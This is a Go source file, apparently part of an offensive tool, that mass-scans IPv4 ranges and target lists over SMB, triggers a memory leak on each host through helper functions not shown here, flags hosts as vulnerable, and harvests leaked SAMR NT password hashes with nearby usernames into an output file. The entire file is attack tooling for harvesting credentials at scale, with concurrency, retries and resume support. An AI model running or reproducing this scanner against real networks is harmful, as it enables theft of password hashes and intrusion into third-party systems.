package main

import (
	"bufio"
	"bytes"
	"context"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"
)

const maxExpandTargets = 65536

type scanTarget struct {
	host string
	port string
}

func (t scanTarget) addr() string {
	return net.JoinHostPort(t.host, t.port)
}

func (t scanTarget) display() string {
	if t.port == "445" && !strings.Contains(t.host, ":") {
		return t.host
	}
	if t.port == "445" && strings.Contains(t.host, ":") {
		return "[" + t.host + "]"
	}
	return net.JoinHostPort(t.host, t.port)
}

type hashHit struct {
	hex  string
	user string
}

type scanResult struct {
	target   scanTarget
	status   string // "VULN", "SAFE", "ERROR"
	returned int
	needed   int
	errcode  uint32
	nz       int
	hashes   []hashHit
	err      error
	dur      time.Duration
}

func parseScanTimeout(s string) (time.Duration, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return 10 * time.Second, nil
	}
	if secs, err := strconv.ParseFloat(s, 64); err == nil {
		if secs <= 0 {
			return 0, fmt.Errorf("must be > 0")
		}
		return time.Duration(secs * float64(time.Second)), nil
	}
	d, err := time.ParseDuration(s)
	if err != nil {
		return 0, fmt.Errorf("invalid duration %q (use seconds or e.g. 5s)", s)
	}
	if d <= 0 {
		return 0, fmt.Errorf("must be > 0")
	}
	return d, nil
}

func normalizePort(p string) (string, error) {
	p = strings.TrimSpace(p)
	if p == "" {
		return "445", nil
	}
	n, err := strconv.Atoi(p)
	if err != nil || n < 1 || n > 65535 {
		return "", fmt.Errorf("invalid port %q", p)
	}
	return strconv.Itoa(n), nil
}

func parseIPv4(s string) net.IP {
	ip := net.ParseIP(strings.TrimSpace(s))
	if ip == nil {
		return nil
	}
	return ip.To4()
}

func expandIPv4CIDR(spec, defaultPort string) ([]scanTarget, error) {
	ip, ipnet, err := net.ParseCIDR(spec)
	if err != nil {
		return nil, fmt.Errorf("invalid CIDR %q: %v", spec, err)
	}
	if ip.To4() == nil {
		return nil, fmt.Errorf("only IPv4 CIDR is supported: %q", spec)
	}
	ones, bits := ipnet.Mask.Size()
	if bits != 32 {
		return nil, fmt.Errorf("unsupported CIDR mask for %q", spec)
	}
	start := binary.BigEndian.Uint32(ipnet.IP.To4())
	total := uint64(1) << uint(32-ones)
	count := total
	if ones <= 30 {
		// Skip network and broadcast addresses for normal subnets.
		start++
		count -= 2
	}
	if count > maxExpandTargets {
		return nil, fmt.Errorf("CIDR %q expands to %d hosts (limit %d); split it into smaller ranges", spec, count, maxExpandTargets)
	}
	out := make([]scanTarget, 0, count)
	for i := uint64(0); i < count; i++ {
		ipb := make(net.IP, 4)
		binary.BigEndian.PutUint32(ipb, start+uint32(i))
		out = append(out, scanTarget{host: ipb.String(), port: defaultPort})
	}
	return out, nil
}

// expandIPv4Range supports both 192.168.1.10-20 (last octet) and
// 192.168.1.10-192.168.1.20 (full IPv4 range).
func expandIPv4Range(spec, defaultPort string) ([]scanTarget, bool, error) {
	idx := strings.Index(spec, "-")
	if idx <= 0 || idx != strings.LastIndex(spec, "-") {
		return nil, false, nil
	}
	left := strings.TrimSpace(spec[:idx])
	right := strings.TrimSpace(spec[idx+1:])
	s4 := parseIPv4(left)
	if s4 == nil {
		return nil, false, nil
	}
	var e4 net.IP
	if r4 := parseIPv4(right); r4 != nil {
		e4 = r4
	} else {
		n, err := strconv.Atoi(right)
		if err != nil || n < 0 || n > 255 {
			return nil, false, nil
		}
		e4 = net.IPv4(s4[0], s4[1], s4[2], byte(n)).To4()
	}
	start := binary.BigEndian.Uint32(s4)
	end := binary.BigEndian.Uint32(e4)
	if end < start {
		return nil, false, fmt.Errorf("invalid IPv4 range %q (end < start)", spec)
	}
	count := uint64(end-start) + 1
	if count > maxExpandTargets {
		return nil, false, fmt.Errorf("IPv4 range %q expands to %d hosts (limit %d)", spec, count, maxExpandTargets)
	}
	out := make([]scanTarget, 0, count)
	for x := start; ; x++ {
		ipb := make(net.IP, 4)
		binary.BigEndian.PutUint32(ipb, x)
		out = append(out, scanTarget{host: ipb.String(), port: defaultPort})
		if x == end {
			break
		}
	}
	return out, true, nil
}

func expandTargetSpec(spec, defaultPort string) ([]scanTarget, error) {
	spec = strings.TrimSpace(spec)
	if spec == "" {
		return nil, nil
	}
	lower := strings.ToLower(spec)
	if strings.HasPrefix(lower, "smb://") {
		spec = spec[len("smb://"):]
		spec = strings.TrimSuffix(spec, "/")
	} else if strings.Contains(spec, "://") {
		return nil, fmt.Errorf("unsupported target scheme in %q", spec)
	}
	if strings.Contains(spec, "/") {
		ts, err := expandIPv4CIDR(spec, defaultPort)
		if err != nil {
			return nil, err
		}
		return ts, nil
	}
	if strings.Contains(spec, "-") {
		ts, ok, err := expandIPv4Range(spec, defaultPort)
		if err != nil {
			return nil, err
		}
		if ok {
			return ts, nil
		}
	}

	host, port := spec, defaultPort
	if h, p, err := net.SplitHostPort(spec); err == nil {
		host = h
		port = p
	} else if strings.HasPrefix(spec, "[") && strings.HasSuffix(spec, "]") {
		host = spec[1 : len(spec)-1]
	} else if ip := net.ParseIP(spec); ip != nil {
		host = spec
	}
	host = strings.TrimSpace(host)
	if host == "" {
		return nil, fmt.Errorf("empty target %q", spec)
	}
	if strings.ContainsAny(host, " \t\r\n") {
		return nil, fmt.Errorf("invalid host %q", host)
	}
	port, err := normalizePort(port)
	if err != nil {
		return nil, fmt.Errorf("%v in target %q", err, spec)
	}
	return []scanTarget{{host: host, port: port}}, nil
}

func readTargetLines(path string, stdin io.Reader) ([]string, error) {
	var r io.Reader
	if path == "-" {
		r = stdin
	} else {
		f, err := os.Open(path)
		if err != nil {
			return nil, err
		}
		defer f.Close()
		r = f
	}
	sc := bufio.NewScanner(r)
	sc.Buffer(make([]byte, 64*1024), 1024*1024)
	var out []string
	first := true
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if first {
			line = strings.TrimPrefix(line, "\ufeff")
			first = false
		}
		if i := strings.Index(line, "#"); i >= 0 {
			line = strings.TrimSpace(line[:i])
		}
		if line == "" {
			continue
		}
		out = append(out, line)
	}
	if err := sc.Err(); err != nil {
		return nil, err
	}
	return out, nil
}

func loadScanTargets(a *options, defaultPort string) ([]scanTarget, error) {
	var raw []string
	raw = append(raw, a.targets...)
	if a.listFile != "" {
		lines, err := readTargetLines(a.listFile, os.Stdin)
		if err != nil {
			return nil, fmt.Errorf("cannot read target list %s: %v", a.listFile, err)
		}
		raw = append(raw, lines...)
	}
	if len(raw) == 0 {
		return nil, fmt.Errorf("no targets found")
	}
	seen := map[string]bool{}
	var out []scanTarget
	skipped := 0
	for _, entry := range raw {
		for _, spec := range strings.Split(entry, ",") {
			spec = strings.TrimSpace(spec)
			if spec == "" {
				continue
			}
			ts, err := expandTargetSpec(spec, defaultPort)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[!] skipping target %q: %v\n", spec, err)
				skipped++
				continue
			}
			for _, t := range ts {
				key := t.addr()
				if seen[key] {
					continue
				}
				seen[key] = true
				out = append(out, t)
			}
		}
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no valid targets found (%d skipped)", skipped)
	}
	if a.limit > 0 && len(out) > a.limit {
		out = out[:a.limit]
	}
	return out, nil
}

func openScanFile(path string, appendMode bool) (*os.File, error) {
	flags := os.O_CREATE | os.O_WRONLY
	if appendMode {
		flags |= os.O_APPEND
	} else {
		flags |= os.O_TRUNC
	}
	return os.OpenFile(path, flags, 0644)
}

func samePath(a, b string) bool {
	if a == "" || b == "" {
		return false
	}
	aa, err1 := filepath.Abs(a)
	bb, err2 := filepath.Abs(b)
	if err1 == nil && err2 == nil {
		return strings.EqualFold(filepath.Clean(aa), filepath.Clean(bb))
	}
	return filepath.Clean(a) == filepath.Clean(b)
}

func loadResumeDone(detailsPath, outPath string) map[string]bool {
	done := map[string]bool{}
	if outPath != "" && outPath != "-" {
		if data, err := os.ReadFile(outPath); err == nil {
			for _, ln := range strings.Split(string(data), "\n") {
				ln = strings.TrimSpace(ln)
				if ln != "" {
					done[ln] = true
				}
			}
		}
	}
	if detailsPath != "" {
		if data, err := os.ReadFile(detailsPath); err == nil {
			for _, ln := range strings.Split(string(data), "\n") {
				ln = strings.TrimSpace(ln)
				if ln == "" || strings.HasPrefix(ln, "target\t") {
					continue
				}
				fields := strings.Split(ln, "\t")
				if len(fields) > 0 && fields[0] != "" {
					done[fields[0]] = true
				}
			}
		}
	}
	return done
}

func sanitizeField(s string) string {
	s = strings.ReplaceAll(s, "\t", " ")
	s = strings.ReplaceAll(s, "\r", " ")
	s = strings.ReplaceAll(s, "\n", " ")
	return s
}

func probeScanTargetOnce(t scanTarget, a *options, timeout time.Duration) scanResult {
	start := time.Now()
	res := scanResult{target: t}
	conn, err := openLeakConnTimeout(t.addr(), a.user, a.password, a.domain, a.service, timeout)
	if err != nil {
		res.status = "ERROR"
		res.err = err
		res.dur = time.Since(start)
		return res
	}
	defer conn.close()

	buf, needed, errcode, err := conn.leakOnce(a.offered)
	res.dur = time.Since(start)
	if err != nil {
		res.status = "ERROR"
		res.err = err
		return res
	}
	res.returned = len(buf)
	res.needed = needed
	res.errcode = errcode

	tail := buf
	if len(tail) > sspLen {
		tail = tail[sspLen:]
	} else {
		tail = nil
	}
	for _, b := range tail {
		if b != 0 {
			res.nz++
		}
	}
	if res.nz > 0 {
		res.status = "VULN"
	} else {
		res.status = "SAFE"
	}

	seen := map[string]bool{}
	for _, h := range extractSamrNTHashes(buf) {
		hx := hex.EncodeToString(h)
		if seen[hx] {
			continue
		}
		seen[hx] = true
		who := ""
		if idx := bytes.Index(buf, h); idx >= 0 {
			who = usernameNear(buf, idx, 352)
		}
		res.hashes = append(res.hashes, hashHit{hex: hx, user: who})
	}
	return res
}

func probeScanTarget(t scanTarget, a *options, timeout time.Duration, ctx context.Context) scanResult {
	var res scanResult
	attempts := a.retries + 1
	for attempt := 0; attempt < attempts; attempt++ {
		if ctx.Err() != nil {
			return scanResult{target: t, status: "ERROR", err: fmt.Errorf("interrupted")}
		}
		res = probeScanTargetOnce(t, a, timeout)
		if res.status != "ERROR" {
			return res
		}
		if attempt+1 < attempts {
			select {
			case <-ctx.Done():
				return res
			case <-time.After(250 * time.Millisecond):
			}
		}
	}
	return res
}

func doScan(a *options) int {
	if !containsStr(services, a.service) {
		fmt.Fprintf(os.Stderr, "[-] unsupported service %q\n", a.service)
		return 1
	}
	timeout, err := parseScanTimeout(a.timeout)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] invalid --timeout: %v\n", err)
		return 2
	}
	port, err := normalizePort(a.port)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] %v\n", err)
		return 2
	}
	if a.out != "" && a.details != "" && samePath(a.out, a.details) {
		fmt.Fprintln(os.Stderr, "[-] --out and --details must be different files")
		return 2
	}
	if a.out != "" && a.hashesOut != "" && samePath(a.out, a.hashesOut) {
		fmt.Fprintln(os.Stderr, "[-] --out and --hashes-out must be different files")
		return 2
	}
	if a.details != "" && a.hashesOut != "" && samePath(a.details, a.hashesOut) {
		fmt.Fprintln(os.Stderr, "[-] --details and --hashes-out must be different files")
		return 2
	}

	targets, err := loadScanTargets(a, port)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] %v\n", err)
		return 1
	}

	if a.resume {
		done := loadResumeDone(a.details, a.out)
		if len(done) > 0 {
			filtered := make([]scanTarget, 0, len(targets))
			for _, t := range targets {
				if !done[t.display()] {
					filtered = append(filtered, t)
				}
			}
			skipped := len(targets) - len(filtered)
			if skipped > 0 {
				fmt.Printf("[*] resume: skipping %d already-scanned target(s)\n", skipped)
			}
			if len(filtered) == 0 {
				fmt.Println("[*] all targets already scanned; nothing to do")
				return 0
			}
			targets = filtered
		}
	}

	var outFile, detailsFile, hashFile *os.File
	if a.out != "" {
		outFile, err = openScanFile(a.out, a.resume)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot open output %s: %v\n", a.out, err)
			return 1
		}
		defer outFile.Close()
	}
	if a.details != "" {
		detailsFile, err = openScanFile(a.details, a.resume)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot open details %s: %v\n", a.details, err)
			return 1
		}
		defer detailsFile.Close()
		if fi, statErr := detailsFile.Stat(); statErr == nil && fi.Size() == 0 {
			fmt.Fprintln(detailsFile, "target\tstatus\treturned\tneeded\terrcode\tnonzero\thashes\tduration_ms\terror")
		}
	}
	hashSeen := map[string]bool{}
	if a.hashesOut != "" {
		if a.resume {
			if data, rerr := os.ReadFile(a.hashesOut); rerr == nil {
				for _, ln := range strings.Split(string(data), "\n") {
					fields := strings.Split(strings.TrimSpace(ln), "\t")
					if len(fields) > 0 && fields[0] != "" {
						hashSeen[fields[0]] = true
					}
				}
			}
		}
		hashFile, err = openScanFile(a.hashesOut, a.resume)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot open hashes output %s: %v\n", a.hashesOut, err)
			return 1
		}
		defer hashFile.Close()
	}

	total := len(targets)
	workers := a.concurrency
	if workers > total {
		workers = total
	}
	if workers < 1 {
		workers = 1
	}
	fmt.Printf("[*] scanning %d target(s): concurrency=%d timeout=%s service=%s offered=%d\n",
		total, workers, timeout, a.service, a.offered)
	if outFile != nil {
		fmt.Printf("[*] vulnerable targets -> %s\n", a.out)
	}
	if detailsFile != nil {
		fmt.Printf("[*] details -> %s\n", a.details)
	}
	if hashFile != nil {
		fmt.Printf("[*] hashes -> %s\n", a.hashesOut)
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt)
	defer stop()

	targetCh := make(chan scanTarget)
	resCh := make(chan scanResult, workers*2)
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range targetCh {
				if ctx.Err() != nil {
					return
				}
				resCh <- probeScanTarget(t, a, timeout, ctx)
			}
		}()
	}
	go func() {
		wg.Wait()
		close(resCh)
	}()
	go func() {
		defer close(targetCh)
		for _, t := range targets {
			select {
			case <-ctx.Done():
				return
			case targetCh <- t:
			}
		}
	}()

	start := time.Now()
	processed := 0
	vulnCount, safeCount, errCount := 0, 0, 0
	uniqueHashes := map[string]bool{}
	for res := range resCh {
		processed++
		line := res.target.display()
		switch res.status {
		case "VULN":
			vulnCount++
			if outFile != nil {
				fmt.Fprintln(outFile, line)
			}
			hashSummary := ""
			if len(res.hashes) > 0 {
				hashSummary = fmt.Sprintf(" hashes=%d", len(res.hashes))
				if !a.quiet {
					hashSummary += " [" + res.hashes[0].hex + "]"
				}
			}
			fmt.Printf("[%d/%d] [+] VULN  %s  nz=%d returned=%d%s\n",
				processed, total, line, res.nz, res.returned, hashSummary)
			for _, h := range res.hashes {
				uniqueHashes[h.hex] = true
				if hashFile != nil && !hashSeen[h.hex] {
					hashSeen[h.hex] = true
					fmt.Fprintf(hashFile, "%s\t%s\t%s\n", h.hex, sanitizeField(h.user), line)
				}
			}
		case "SAFE":
			safeCount++
			if !a.quiet {
				fmt.Printf("[%d/%d] [-] safe  %s  returned=%d\n", processed, total, line, res.returned)
			}
		default:
			errCount++
			if !a.quiet {
				fmt.Printf("[%d/%d] [!] ERROR %s  %v\n", processed, total, line, res.err)
			}
		}
		if detailsFile != nil {
			hashList := make([]string, len(res.hashes))
			for i, h := range res.hashes {
				hashList[i] = h.hex
			}
			errStr := ""
			if res.err != nil {
				errStr = sanitizeField(res.err.Error())
			}
			fmt.Fprintf(detailsFile, "%s\t%s\t%d\t%d\t0x%08x\t%d\t%s\t%d\t%s\n",
				line, res.status, res.returned, res.needed, res.errcode, res.nz,
				strings.Join(hashList, ","), res.dur.Milliseconds(), errStr)
		}
	}

	elapsed := time.Since(start)
	interrupted := ctx.Err() != nil
	if interrupted {
		fmt.Println("\n[!] interrupted")
	}
	fmt.Printf("\n=== scan summary ===\n")
	fmt.Printf("  targets=%d scanned=%d vulnerable=%d safe=%d errors=%d unique_hashes=%d elapsed=%s\n",
		total, processed, vulnCount, safeCount, errCount, len(uniqueHashes), elapsed.Round(time.Millisecond))
	if outFile != nil {
		fmt.Printf("  vulnerable list: %s\n", a.out)
	}
	if detailsFile != nil {
		fmt.Printf("  details: %s\n", a.details)
	}
	if hashFile != nil {
		fmt.Printf("  hashes: %s\n", a.hashesOut)
	}
	if vulnCount > 0 {
		return 0
	}
	return 1
}
